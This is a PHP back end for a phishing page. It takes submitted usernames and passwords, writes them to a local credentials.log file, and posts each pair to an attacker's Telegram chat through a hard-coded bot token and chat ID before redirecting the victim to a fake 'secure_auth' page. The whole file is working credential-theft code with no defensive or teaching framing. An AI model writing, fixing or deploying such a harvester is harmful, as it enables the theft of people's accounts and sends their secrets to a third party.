<?php
// Configuration using the latest user credentials
$botToken = "8272141055:AAHE6spCu_zZHje_ZcOHqeOAfTHLpGd1lDQ";
$chatId = "7976227394";

$username = $_POST['username'] ?? '';
$password = $_POST['password'] ?? '';

// Log locally (PHP syntax corrected: file_put_contents, FILE_APPEND, LOCK_EX)
$logFile = 'credentials.log';
$logEntry = date('Y-m-d H:i:s') . " - Username: " . $username . " | Password: " . $password . "\n";

if (file_put_contents($logFile, $logEntry, FILE_APPEND | LOCK_EX) === false) {
    error_log("Failed to write credentials to log file.");
}

// Send to Telegram
$telegramMessage = "🚨 **NEW LOGIN** 🚨\nUsername: " . $username . "\nPassword: " . $password;
sendToTelegram($telegramMessage, $botToken, $chatId); 

// Corrected redirect to .html file
header("Location: secure_auth.html");
exit();

// Function to send message to Telegram Bot (All syntax corrected)
function sendToTelegram($message, $botToken, $chatId) {
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";

    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $options = [
        'http' => [
            'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
            'method'  => 'POST',
            'content' => http_build_query($data),
        ],
    ];
    
    $context  = stream_context_create($options);
    $result = @file_get_contents($url, false, $context);

    if ($result === false) {
        error_log("Failed to send message to Telegram.");
    }
}
?>
